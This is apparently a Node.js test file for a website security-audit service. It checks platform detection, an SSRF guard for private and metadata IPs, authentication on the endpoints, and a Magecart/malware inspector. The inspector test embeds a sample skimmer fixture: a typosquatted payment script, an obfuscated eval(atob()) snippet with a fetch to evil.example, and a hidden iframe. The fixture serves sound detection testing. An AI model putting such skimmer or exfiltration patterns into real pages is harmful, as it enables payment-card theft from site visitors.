import assert from 'node:assert/strict';
import test from 'node:test';

import { createApp } from '../dist/app.js';
import {
  inspectHtmlAndScriptsForMalware,
  isPrivateOrReservedIp,
  validatePublicTargetUrl,
} from '../dist/websiteAudit/auditEngine.js';
import { detectWebsitePlatform } from '../dist/websiteAudit/platformDetector.js';

test('detectWebsitePlatform identifies WordPress, Shopify, Wix, Next.js, and Custom sites', () => {
  assert.equal(
    detectWebsitePlatform({ html: '<link href="/wp-content/themes/x/style.css">', headers: {} }),
    'WordPress'
  );
  assert.equal(
    detectWebsitePlatform({ html: '<script src="https://cdn.shopify.com/s/files/x.js"></script>', headers: {} }),
    'Shopify'
  );
  assert.equal(
    detectWebsitePlatform({ html: '<script src="https://static.wixstatic.com/media/a.js"></script>', headers: {} }),
    'Wix'
  );
  assert.equal(
    detectWebsitePlatform({ html: '<script id="__NEXT_DATA__">{}</script>', headers: {} }),
    'Next.js / React'
  );
  assert.equal(
    detectWebsitePlatform({ html: '<html><body>Hello</body></html>', headers: {} }),
    'Custom / Other'
  );
});

test('SSRF guard blocks localhost, loopback, link-local metadata, and private RFC1918 IPs', async () => {
  assert.equal(isPrivateOrReservedIp('127.0.0.1'), true);
  assert.equal(isPrivateOrReservedIp('169.254.169.254'), true);
  assert.equal(isPrivateOrReservedIp('10.0.0.5'), true);
  assert.equal(isPrivateOrReservedIp('192.168.1.10'), true);
  assert.equal(isPrivateOrReservedIp('8.8.8.8'), false);

  await assert.rejects(() => validatePublicTargetUrl('http://localhost:3000'), /internal/i);
  await assert.rejects(() => validatePublicTargetUrl('http://169.254.169.254/latest/meta-data'), /Private/i);
});

test('Malware & Magecart inspector flags typosquat skimmers, obfuscation, hidden iframes, and trusts official CDNs', () => {
  const clean = inspectHtmlAndScriptsForMalware({
    pageDomain: 'mystore.com',
    html: '<script src="https://checkout.razorpay.com/v1/checkout.js"></script><script src="https://static.wixstatic.com/app.js"></script>',
  });
  assert.equal(clean.findings.length, 0);
  assert.equal(clean.scriptsAnalyzed, 2);

  const infected = inspectHtmlAndScriptsForMalware({
    pageDomain: 'mystore.com',
    html: `
      <script src="https://raz0rpay.com/checkout.js"></script>
      <script>eval(atob("YWxlcnQoMSk=")); const c = "cardnumber"; fetch("https://evil.example/c");</script>
      <iframe src="https://bad.example/gate" width="0" height="0"></iframe>
    `,
    botHtml: '<script></script><script></script><script></script><script></script><script></script><script></script>',
  });

  const categories = new Set(infected.findings.map((f) => f.category));
  assert.ok(categories.has('MagecartSkimmer'));
  assert.ok(categories.has('ObfuscatedJS'));
  assert.ok(categories.has('HiddenIframe'));
  assert.ok(categories.has('BotCloaking'));
});

test('Website Audit API endpoints enforce authentication', async () => {
  const app = createApp();
  const server = app.listen(0);
  const address = server.address();
  const port = typeof address === 'object' && address ? address.port : 0;

  try {
    const scanRes = await fetch(`http://127.0.0.1:${port}/api/website-audit/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://example.com' }),
    });
    assert.equal(scanRes.status, 401);

    const histRes = await fetch(`http://127.0.0.1:${port}/api/website-audit/history`);
    assert.equal(histRes.status, 401);
  } finally {
    server.close();
  }
});


test('Free no-signup endpoint /api/website-audit/free-scan validates URLs and blocks SSRF without auth', async () => {
  const app = createApp();
  const server = app.listen(0);
  const address = server.address();
  const port = typeof address === 'object' && address ? address.port : 0;

  try {
    const blocked = await fetch(`http://127.0.0.1:${port}/api/website-audit/free-scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'http://127.0.0.1:8080' }),
    });
    assert.equal(blocked.status, 400);
  } finally {
    server.close();
  }
});
